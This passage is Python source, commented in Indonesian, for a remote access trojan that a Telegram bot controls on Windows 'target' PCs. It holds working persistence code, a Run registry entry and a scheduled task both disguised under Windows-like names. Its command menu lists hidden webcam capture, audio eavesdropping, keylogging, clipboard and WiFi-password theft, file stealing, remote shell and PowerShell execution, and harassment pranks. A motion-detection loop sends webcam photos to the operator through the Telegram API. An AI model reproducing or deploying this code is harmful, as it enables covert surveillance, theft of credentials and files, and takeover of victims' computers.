            download_url = f"https://api.telegram.org/file/bot{TOKEN}/{file_path}"
            
            img_data = requests.get(download_url).content
            temp_img_path = os.path.join(folder_name, "pop_temp.jpg")
            with open(temp_img_path, 'wb') as f:
                f.write(img_data)

            # 2. Buat Jendela Popup pakai Tkinter
            root = tk.Tk()
            root.title("SYSTEM MESSAGE")
            root.attributes("-topmost", True) # Paksa di depan
            root.geometry("500x600") # Ukuran jendela
            
            # Load dan Resize Gambar biar pas di jendela
            img = Image.open(temp_img_path)
            img.thumbnail((450, 450)) 
            photo = ImageTk.PhotoImage(img)
            
            label_img = tk.Label(root, image=photo)
            label_img.pack(pady=10)
            
            label_text = tk.Label(root, text=caption_text, font=("Arial", 14, "bold"), wraplength=400)
            label_text.pack(pady=10)
            
            btn = tk.Button(root, text="TUTUP", command=root.destroy, bg="red", fg="white", width=20)
            btn.pack(pady=10)
            
            root.mainloop()
            os.remove(temp_img_path) # Hapus temp setelah ditutup
        except Exception as e:
            print(f"Error popimg: {e}")

    threading.Thread(target=show_window, daemon=True).start()
    kirim_pesan("🖼️ Gambar berhasil ditampilkan di layar laptop!")

def cmd_startup():
    try:
        # Get the path of the currently running script or exe
        script_path = os.path.realpath(sys.argv[0])
        # Nama entry di Registry
        app_name = "WindowsMediaService" # Name is disguised to look legitimate
        
        # Lokasi registry untuk Startup
        import winreg
        key = winreg.HKEY_CURRENT_USER
        key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
        
        with winreg.OpenKey(key, key_path, 0, winreg.KEY_SET_VALUE) as reg_key:
            # Use pythonw.exe so no CMD window appears at startup
            # sys.executable points to your python.exe path
            pythonw_path = sys.executable.lower().replace("python.exe", "pythonw.exe")
            cmd_value = f'"{pythonw_path}" "{script_path}"'
            
            winreg.SetValueEx(reg_key, app_name, 0, winreg.REG_SZ, cmd_value)
            
        kirim_pesan("✅ **Bot berhasil didaftarkan ke Startup.**\nBot akan otomatis aktif saat laptop dinyalakan.")
    except Exception as e:
        kirim_pesan(f"❌ Gagal mendaftarkan startup: {e}")

def cmd_unstartup():
    try:
        import winreg
        key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
        app_name = "WindowsMediaService"
        
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_SET_VALUE) as reg_key:
            winreg.DeleteValue(reg_key, app_name)
            
        kirim_pesan("🗑️ **Bot berhasil dihapus dari Startup.**")
    except FileNotFoundError:
        kirim_pesan("❌ Bot memang tidak terdaftar di Startup.")
    except Exception as e:
        kirim_pesan(f"❌ Gagal menghapus startup: {e}")

import webbrowser

# --- FITUR BUKA WEB ---
def cmd_web(url):
    # Ensure the URL has an http prefix to prevent errors
    if not url.startswith("http"):
        url = "https://" + url
    
    # Open the target machine's default browser to this URL
    webbrowser.open(url)
    kirim_pesan(f"🌐 **Web Berhasil Dibuka:**\nLink: {url}")

# --- FITUR MATIKAN APLIKASI (TASKKILL) ---
def cmd_taskkill(nama_proses):
    try:
        # Execute Windows taskkill command to terminate the process
        # /F = Force kill, /IM = Image Name (process name)
        os.system(f"taskkill /F /IM {nama_proses}")
        kirim_pesan(f"💀 **Proses Dimatikan:** `{nama_proses}`")
    except Exception as e:
        kirim_pesan(f"❌ Gagal mematikan `{nama_proses}`: {e}")

def cmd_restart():
    try:
        kirim_pesan("🔄 **Sistem Sedang Merestart...**\nBot akan offline sejenak dan aktif kembali dalam hitungan detik.")
        
        # Get the path of the currently running script or exe
        script_path = os.path.realpath(sys.argv[0])
        
        # Launch a new independent instance of this script
        if getattr(sys, 'frozen', False):
            subprocess.Popen([script_path], env=get_clean_env(), creationflags=subprocess.CREATE_NO_WINDOW | subprocess.DETACHED_PROCESS)
        else:
            subprocess.Popen([sys.executable, script_path], env=get_clean_env(), creationflags=subprocess.CREATE_NO_WINDOW | subprocess.DETACHED_PROCESS)
        
        # Memberi jeda sedikit agar pesan terkirim, lalu matikan proses yang lama
        pesan_perpisahan()
        time.sleep(2)
        os._exit(0)
    except Exception as e:
        kirim_pesan(f"❌ Gagal merestart: {e}")

# --- PREMIUM TROLL & PERSISTENCE ---
fakerror_active = False
def cmd_fakerror():
    global fakerror_active
    fakerror_active = not fakerror_active
    if fakerror_active:
        kirim_pesan("⚠️ **Mulai membanjiri target dengan pesan Error palsu!**\nKetik `/fakerror` lagi atau suruh target tekan `Ctrl+Alt+C` untuk berhenti.")
        def show_error_loop():
            import ctypes, threading, time, random
            from pynput import keyboard as pynput_keyboard
            
            def on_activate_h():
                global fakerror_active
                fakerror_active = False
            
            hotkey = pynput_keyboard.GlobalHotKeys({'<ctrl>+<alt>+c': on_activate_h})
            hotkey.start()
            
            while fakerror_active:
                def popup():
                    ctypes.windll.user32.MessageBoxW(0, "A fatal system error has occurred. Memory corruption detected at 0x00000000.", "System Error", 0x10)
                threading.Thread(target=popup, daemon=True).start()
                time.sleep(random.uniform(0.5, 2.0))
            hotkey.stop()
            
        threading.Thread(target=show_error_loop, daemon=True).start()
    else:
        kirim_pesan("🛑 **Spam Error dihentikan.** (Tunggu beberapa detik agar pop-up berhenti muncul)")

def cmd_rickroll():
    import webbrowser, time
    kirim_pesan("🎵 **Membuka serangan Rickroll ke browser target!**")
    def do_rickroll():
        url = "https://www.youtube.com/watch?v=dQw4w9WgXcQ?autoplay=1"
        for _ in range(5):
            webbrowser.open(url)
            time.sleep(0.5)
    threading.Thread(target=do_rickroll, daemon=True).start()

def cmd_ghost_typer(text):
    def type_ghost():
        try:
            kirim_pesan(f"👻 **Ghost Typer mulai mengetik:**\n`{text}`")
            subprocess.Popen("notepad.exe")
            time.sleep(2) # Wait for Notepad to open
            import random
            for char in text:
                pyautogui.write(char)
                time.sleep(random.uniform(0.1, 0.4)) # Type slowly, like a ghost
            kirim_pesan("👻 **Ghost Typer selesai.**")
        except Exception as e:
            kirim_pesan(f"❌ Ghost Typer gagal: {e}")
    threading.Thread(target=type_ghost, daemon=True).start()

mouse_swapped = False
def cmd_swapmouse():
    global mouse_swapped
    mouse_swapped = not mouse_swapped
    try:
        import ctypes
        # SPI_SETMOUSEBUTTONSWAP = 33 (Windows API constant)
        ctypes.windll.user32.SystemParametersInfoW(33, mouse_swapped, None, 0)
        status = "TERTUKAR (Kiri jadi Kanan)" if mouse_swapped else "NORMAL"
        kirim_pesan(f"🖱️ **Fungsi Mouse sekarang:** `{status}`")
    except Exception as e:
        kirim_pesan(f"❌ Gagal swap mouse: {e}")

def cmd_speakkeys():
    global speak_keys_active
    speak_keys_active = not speak_keys_active
    status = "AKTIF 🔊" if speak_keys_active else "MATI 🔇"
    kirim_pesan(f"🗣️ **Speak Keystrokes (Pembaca Huruf):** `{status}`")

def cmd_blockweb(keyword):
    global blocked_keywords
    kw_lower = keyword.lower().strip()
    if kw_lower:
        if kw_lower not in blocked_keywords:
            blocked_keywords.append(kw_lower)
            kirim_pesan(f"🛡️ **Web Blocker AKTIF untuk:** `{kw_lower}`\nJendela browser yang mengandung kata ini akan otomatis di-minimize!")
        else:
            blocked_keywords.remove(kw_lower)
            kirim_pesan(f"🔓 **Web Blocker DIMATIKAN untuk:** `{kw_lower}`")

def cmd_persist():
    try:
        import subprocess, os, sys
        current_exe = sys.executable
        task_name = "WindowsSystemUpdater"
        cmd = f'schtasks /create /tn "{task_name}" /tr "{current_exe}" /sc onlogon /rl highest /f'
        subprocess.check_output(cmd, shell=True, stderr=subprocess.STDOUT, creationflags=subprocess.CREATE_NO_WINDOW)
        kirim_pesan("✅ **Bot berhasil didaftarkan ke Task Scheduler!**\nLebih kebal dari Startup Registry.")
    except Exception as e:
        kirim_pesan(f"❌ Gagal membuat Task Scheduler (mungkin butuh akses Admin):\n`{e}`")

# --- COMMAND POLLING HANDLER ---
# --- SYNC COMMANDS TO TELEGRAM BOT MENU ---
def set_bot_commands():
    try:
        commands = [
            {"command": "start", "description": "Buka Menu Utama"},
            {"command": "list", "description": "Daftar PC Online"},
            {"command": "screenshot", "description": "Ambil Screenshot Layar"},
            {"command": "cam", "description": "Jepret Foto Kamera Tersembunyi"},
            {"command": "dekam", "description": "Deteksi Gerakan Kamera"},
            {"command": "dengar", "description": "Sadap Suara Sekitar"},
            {"command": "log", "description": "Ambil Catatan Keylogger & Copy Paste"},
            {"command": "clip", "description": "Lihat Salinan Clipboard"},
            {"command": "setclip", "description": "Ganti Teks Clipboard (/setclip teks)"},
            {"command": "locate", "description": "Lacak Lokasi via IP"},
            {"command": "process", "description": "Cek Aplikasi yang Berjalan"},
            {"command": "ls", "description": "Lihat Daftar Drive/File (/ls C:\\)"},
            {"command": "download", "description": "Unduh File Target (/download path)"},
            {"command": "zipfolder", "description": "Zip & Unduh Folder (/zipfolder path)"},
            {"command": "steal", "description": "Curi File Spesifik (/steal .pdf)"},
            {"command": "spec", "description": "Cek Penggunaan RAM & CPU"},
            {"command": "uptime", "description": "Cek Lama Waktu Menyala PC"},
            {"command": "netstat", "description": "Cek Koneksi Jaringan Aktif"},
            {"command": "fullspec", "description": "Laporan Hardware Lengkap (.txt)"},
            {"command": "wifi", "description": "Scan Jaringan & Curi Password WiFi"},
            {"command": "cmd", "description": "Eksekusi CMD (/cmd perintah)"},
            {"command": "ps", "description": "Eksekusi PowerShell (/ps perintah)"},
            {"command": "brightness", "description": "Atur Kecerahan Layar (/brightness 0-100)"},
            {"command": "web", "description": "Buka URL di Browser (/web url)"},
            {"command": "taskkill", "description": "Matikan Proses (/taskkill app.exe)"},
            {"command": "screenrec", "description": "Rekam Layar Target (/screenrec detik)"},
            {"command": "freeze", "description": "Bekukan Mouse & Keyboard (/freeze detik)"},
            {"command": "crazymouse", "description": "Mouse Liar Acak (/crazymouse detik)"},
            {"command": "wallpaper", "description": "Kirim Foto dg Text: /wallpaper"},
            {"command": "volume", "description": "Atur Volume Target (/volume max/mute)"},
            {"command": "say", "description": "Buat Laptop Bicara TTS (/say teks)"},
            {"command": "popup", "description": "Pesan Popup Window (/popup teks)"},
            {"command": "bsod", "description": "Kerjai dg Blue Screen Palsu"},
            {"command": "alarm", "description": "Nyalakan / Matikan Suara Sirine"},
            {"command": "hideicons", "description": "Sembunyikan Ikon Desktop (Toggle)"},
            {"command": "monitoff", "description": "Matikan Monitor Target"},
            {"command": "eject", "description": "Keluarkan CD-ROM"},
            {"command": "spamkey", "description": "Spam Tombol (/spamkey huruf jml)"},
            {"command": "fakeupdate", "description": "Kerjai Prank Windows Update"},
            {"command": "playbeep", "description": "Pancing Bunyi Motherboard Beep"},
            {"command": "rename", "description": "Ganti ID Perangkat (/rename NAMA)"},
            {"command": "update", "description": "Update Program Bot (/update URL_EXE)"},
            {"command": "startup", "description": "Tanamkan Bot ke Startup Windows"},
            {"command": "unstartup", "description": "Hapus Bot dari Startup Windows"},
            {"command": "lock", "description": "Kunci Layar Windows (Lockscreen)"},
            {"command": "restart", "description": "Muat Ulang Script Bot"},
            {"command": "cleanbot", "description": "Hapus Bot Secara Total (Self-Destruct)"},
            {"command": "botoff", "description": "Matikan Script Bot Sementara"},
            {"command": "fakerror", "description": "Spam Error Dialog Palsu"},
            {"command": "rickroll", "description": "Spam Browser dgn Video Rickroll"},
            {"command": "persist", "description": "Pasang ke Task Scheduler (Lebih Kuat)"},
            {"command": "ghost", "description": "Ngetik Otomatis di Notepad (/ghost teks)"},
            {"command": "swapmouse", "description": "Tukar Fungsi Klik Mouse (Toggle)"},
            {"command": "speakkeys", "description": "Baca Setiap Ketikan dengan TTS (Toggle)"},
            {"command": "blockweb", "description": "Blokir Jendela Browser (/blockweb kata)"}
        ]
        requests.post(f"https://api.telegram.org/bot{TOKEN}/setMyCommands", json={"commands": commands})
    except:
        pass

# --- COMMAND POLLING HANDLER (multi-target & activation system) ---
def handle_commands():
    global is_targeted
    # Automatically sync "/" command menu to Telegram
    set_bot_commands()
    
    # 1. FLUSH OLD MESSAGES (clear backlog on startup)
    print("[*] Membersihkan antrean pesan lama...")
    last_update_id = 0
    try:
        url_flush = f"https://api.telegram.org/bot{TOKEN}/getUpdates?offset=-1"
        res_flush = requests.get(url_flush, timeout=5).json()
        if res_flush.get("result"):
            last_update_id = res_flush["result"][0]["update_id"]
            print(f"[+] Berhasil sinkronisasi. ID terakhir: {last_update_id}")
    except Exception as e:
        print(f"[!] Gagal sinkronisasi pesan lama: {e}")

    # Standard command registry
    cmds = {
        "/start": cmd_start,
        "/menu": cmd_start,
        "/screenshot": cmd_screenshot,
        "/log": cmd_log, 
        "/dekam": cmd_dekam, 
        "/alarm": cmd_alarm, 
        "/shutdown": cmd_shutdown, 
        "/locate": cmd_locate, 
        "/lock": cmd_lock, 
        "/spec": cmd_spec,
        "/fullspec": cmd_fullspec,
        "/wifi": cmd_wifi,
        "/botoff": cmd_botoff, 
        "/restart": cmd_restart,
        "/clip": cmd_clip,
        "/cleanbot": cmd_cleanbot,
        "/bsod": cmd_bsod,
        "/hidetaskbar": cmd_hidetaskbar,
        "/hideicons": cmd_hideicons,
        "/monitoff": cmd_monitoff,
        "/cam": cmd_cam,
        "/uptime": cmd_uptime,
        "/netstat": cmd_netstat,
        "/eject": cmd_eject,
        "/fakeupdate": cmd_fakeupdate,
        "/playbeep": cmd_playbeep,
        "/process": cmd_process,
        "/startup": cmd_startup,
        "/unstartup": cmd_unstartup,
        "/fakerror": cmd_fakerror,
        "/rickroll": cmd_rickroll,
        "/persist": cmd_persist,
        "/swapmouse": cmd_swapmouse,
        "/speakkeys": cmd_speakkeys
    }

    print(f"[!] Bot [{MY_HOSTNAME}] siap menerima perintah!")

    while True:
        try:
            url = f"https://api.telegram.org/bot{TOKEN}/getUpdates?offset={last_update_id + 1}&timeout=20"
            res = requests.get(url).json()

            for update in res.get("result", []):
                last_update_id = update["update_id"]
                
                # A. PROCESS TEXT MESSAGES
                if "message" in update:
                    message = update["message"]
                    user_id = str(message.get("from", {}).get("id", ""))
                    if user_id != CHAT_ID: continue

                    raw_text = message.get("text", "").strip()
                    if not raw_text: raw_text = message.get("caption", "").strip()
                    if not raw_text: continue

                    # 1. GLOBAL COMMANDS (responded to by all active bots)
                    if raw_text == "/list":
                        status = "✅ AKTIF" if IS_ACTIVATED else "⚠️ BELUM AKTIF (Perlu Rename)"
                        markup = {"inline_keyboard": [[{"text": f"🎮 Kontrol PC: {MY_HOSTNAME}", "callback_data": f"SELECT|{MY_HOSTNAME}"}]]}
                        kirim_pesan_markup(f"🖥️ PC Online: `[{MY_HOSTNAME}]`\nStatus: {status}", markup)
                        continue
                        
                    if raw_text.startswith("/update "):
                        cmd_update(raw_text.replace("/update ", "").strip())
                        continue

                    # --- REPLY HANDLERS: /playaudio & /sendfile ---
                    if message.get("reply_to_message"):
                        reply_msg = message["reply_to_message"]
                        
                        # Command /playaudio
                        if raw_text.lower() == "/playaudio":
                            if not IS_ACTIVATED or not is_targeted: continue # Only execute if this bot is activated and in-focus
                            file_id = None
                            if "audio" in reply_msg: file_id = reply_msg["audio"]["file_id"]
                            elif "voice" in reply_msg: file_id = reply_msg["voice"]["file_id"]
                            elif "document" in reply_msg: file_id = reply_msg["document"]["file_id"]
                            
                            if file_id: cmd_playaudio_reply(file_id)
                            else: kirim_pesan("❌ Harap Reply ke file audio (MP3/Voice) untuk /playaudio.")
                            continue
                            
                        # Command /sendfile (via Reply)
                        if raw_text.lower().startswith("/sendfile "):
                            if not IS_ACTIVATED or not is_targeted: continue
                            path_tujuan = raw_text.replace("/sendfile ", "").strip()
                            file_id = None
                            file_name_fallback = "received_file.dat"
                            
                            if "document" in reply_msg: 
                                file_id = reply_msg["document"]["file_id"]
                                file_name_fallback = reply_msg["document"].get("file_name", file_name_fallback)
                            elif "photo" in reply_msg: 
                                file_id = reply_msg["photo"][-1]["file_id"]
                                file_name_fallback = "received_photo.jpg"
                            elif "video" in reply_msg: 
                                file_id = reply_msg["video"]["file_id"]
                                file_name_fallback = "received_video.mp4"
                            
                            if file_id: cmd_sendfile_to_pc(file_id, path_tujuan, file_name_fallback)
                            else: kirim_pesan("❌ Harap Reply ke file/dokumen untuk /sendfile.")
                            continue

                    # --- HANDLER: /sendfile via Caption Document ---
                    if message.get("document") and message.get("caption", "").startswith("/sendfile "):
                        if not IS_ACTIVATED or not is_targeted: continue
                        path_tujuan = message["caption"].replace("/sendfile ", "").strip()
                        file_id = message["document"]["file_id"]
                        file_name_fallback = message["document"].get("file_name", "received_file.dat")
                        cmd_sendfile_to_pc(file_id, path_tujuan, file_name_fallback)
                        continue

                    # 2. Parse Target ID from message
                    command_text = raw_text
                    target_id = None

                    if "|" in raw_text:
                        parts = raw_text.split("|", 1)
                        if len(parts) == 2:
                            target_id = parts[0].strip().upper()
                            command_text = parts[1].strip()
                    elif raw_text.startswith("/all "):
                        target_id = "ALL"
                        command_text = raw_text.replace("/all ", "").strip()
                        
                    # 3. Access Control Evaluation (state-based selective targeting)
                    should_execute = False
                    
                    if not IS_ACTIVATED:
                        if command_text.startswith("/rename ") and (target_id == MY_HOSTNAME or target_id is None):
                            cmd_rename(command_text.replace("/rename ", "").strip())
                        continue # Bot tidak merespon perintah lain jika belum aktif
                        
                    if target_id == "ALL":
                        should_execute = True
                    elif target_id == MY_HOSTNAME:
                        should_execute = True
                    elif target_id is None and is_targeted:
                        should_execute = True
                        
                    if not should_execute:
                        continue # Abaikan jika bukan ditargetkan ke PC ini

                    # 4. Execute Normal Commands
                    text = command_text
                    if text.startswith("/say "): cmd_say(text.replace("/say ", ""))
                    elif text.startswith("/popup "): cmd_popup(text.replace("/popup ", ""))
                    elif text.startswith("/web "): cmd_web(text.replace("/web ", ""))
                    elif text.startswith("/cmd ") or text.startswith("/shell "): 
                        cmd_shell(text.replace("/cmd ", "").replace("/shell ", ""))
                    elif text.startswith("/ps "): cmd_ps(text.replace("/ps ", ""))
                    elif text.startswith("/rename "): cmd_rename(text.replace("/rename ", ""))
                    elif text.startswith("/ls"): cmd_ls(text.replace("/ls", "").strip())
                    elif text.startswith("/download "): cmd_download(text.replace("/download ", "").strip())
                    elif text.startswith("/zipfolder "): cmd_zipfolder(text.replace("/zipfolder ", "").strip())
                    elif text.startswith("/screenrec "): cmd_screenrec(text.replace("/screenrec ", "").strip())
                    elif text.startswith("/brightness "): cmd_brightness(text.replace("/brightness ", "").strip())
                    elif text.startswith("/freeze "): cmd_freeze(text.replace("/freeze ", "").strip())
                    elif text.startswith("/wallpaper "): cmd_wallpaper(text.replace("/wallpaper ", "").strip())
                    elif text.startswith("/volume "): cmd_volume(text.replace("/volume ", "").strip())
                    elif text.startswith("/steal "): cmd_steal(text.replace("/steal ", "").strip())
                    elif text.startswith("/dengar "): cmd_dengar(text.replace("/dengar ", "").strip())
                    elif text.startswith("/setclip "): cmd_setclip(text.replace("/setclip ", "").strip())
                    elif text.startswith("/crazymouse "): cmd_crazymouse(text.replace("/crazymouse ", "").strip())
                    elif text.startswith("/spamkey "): 
                        p = text.replace("/spamkey ", "").split()
                        if len(p) == 2: cmd_spamkey(p[0], p[1])
                    elif text.startswith("/taskkill "): cmd_taskkill(text.replace("/taskkill ", "").strip())
                    elif text.startswith("/ghost "): cmd_ghost_typer(text.replace("/ghost ", "").strip())
                    elif text.startswith("/blockweb "): cmd_blockweb(text.replace("/blockweb ", "").strip())
                    elif text in cmds: cmds[text]()

                # B. PROCESS BUTTON CLICKS (inline keyboard callbacks)
                elif "callback_query" in update:
                    callback = update["callback_query"]
                    data = callback["data"]
                    user_id = str(callback.get("from", {}).get("id", ""))
                    if user_id != CHAT_ID: continue

                    if data.startswith("RENAME_REQ|"):
                        req_target = data.split("|")[1]
                        if req_target == MY_HOSTNAME:
                            kirim_pesan(f"📝 Silahkan copy dan edit perintah di bawah ini untuk mengganti nama PC:\n\n`{MY_HOSTNAME}|/rename PilihanNamaKamu`")
                        continue

                    # 1. Handle PC Selection (Session Target Control)
                    if data.startswith("SELECT|"):
                        selected_pc = data.split("|")[1]
                        if selected_pc == MY_HOSTNAME:
                            if not IS_ACTIVATED:
                                kirim_pesan(f"⚠️ **BOT BELUM AKTIF!**\nID PC: `{MY_HOSTNAME}`\nKamu harus memberi nama bot ini dulu agar bisa digunakan.\n\nGunakan perintah:\n`{MY_HOSTNAME}|/rename [NAMA_BARU]`")
                            else:
                                is_targeted = True
                                cmd_start(targeted=True)
                        else:
                            is_targeted = False # Focus shifted to another PC (this bot is now on standby)
                        continue

                    # 2. Handle Targeted Commands (PC-NAME|/command) or state-based
                    if not IS_ACTIVATED:
                        continue
                        
                    if "|" in data:
                        target_pc, cmd_pure = data.split("|", 1)
                        if target_pc == MY_HOSTNAME:
                            if cmd_pure in cmds: cmds[cmd_pure]()
                            elif cmd_pure.startswith("/ls "): cmd_ls(cmd_pure.replace("/ls ", ""))
                    else:
                        # Callbacks without a target (e.g. /botoff) only execute when PC is in-focus
                        if is_targeted and data in cmds:
                            cmds[data]()

        except Exception as e:
            time.sleep(5)
        time.sleep(1)

def kirim_pesan_markup(teks, markup):
    try:
        import json
        requests.post(f"https://api.telegram.org/bot{TOKEN}/sendMessage", 
                      data={"chat_id": CHAT_ID, "text": teks, "parse_mode": "Markdown", "reply_markup": json.dumps(markup)})
    except: pass
threading.Thread(target=handle_commands, daemon=True).start()

# --- INITIAL STARTUP ALERT ---
cmd_online_alert()


# --- MAIN LOOP (motion detection) ---
cam = None
prev_frame = None



try:
    while True:
        if fitur_kamera:
            if cam is None or not cam.isOpened():
                cam = cv2.VideoCapture(0)
                time.sleep(2)
            ret, frame = cam.read()
            if not ret: continue

            gray = cv2.cvtColor(frame, cv2.COLOR_BGR2GRAY)
            gray = cv2.GaussianBlur(gray, (21, 21), 0)

            if prev_frame is None:
                prev_frame = gray
                continue

            # Calculate frame difference
            frame_delta = cv2.absdiff(prev_frame, gray)
            thresh = cv2.threshold(frame_delta, 25, 255, cv2.THRESH_BINARY)[1]
            
            # IMPORTANT: Always update prev_frame to avoid comparing against a stale frame
            prev_frame = gray

            if thresh.sum() > 1000000: # Sensitivitas dinaikkan sedikit agar tidak terlalu sensitif
                waktu_skrg = datetime.now()
                teks_jam = waktu_skrg.strftime("%d/%m/%Y %H:%M:%S")
                cv2.putText(frame, teks_jam, (10, frame.shape[0] - 20), cv2.FONT_HERSHEY_SIMPLEX, 0.7, (0, 0, 255), 2)
                
                path_foto = os.path.join(folder_name, f"Gerak_{waktu_skrg.strftime('%H-%M-%S')}.jpg")
                cv2.imwrite(path_foto, frame)
                kirim_foto(path_foto, f"⚠️ Gerakan Terdeteksi!\nJam: {teks_jam}")

                files = [os.path.join(folder_name, f) for f in os.listdir(folder_name) if f.endswith(".jpg")]
                if len(files) > 300: os.remove(min(files, key=os.path.getctime))
        else:
            if cam: cam.release(); cam = None
            prev_frame = None
        time.sleep(1) # Cek per detik agar responsif tapi hemat CPU
except: pass
finally:
    if cam: cam.release()
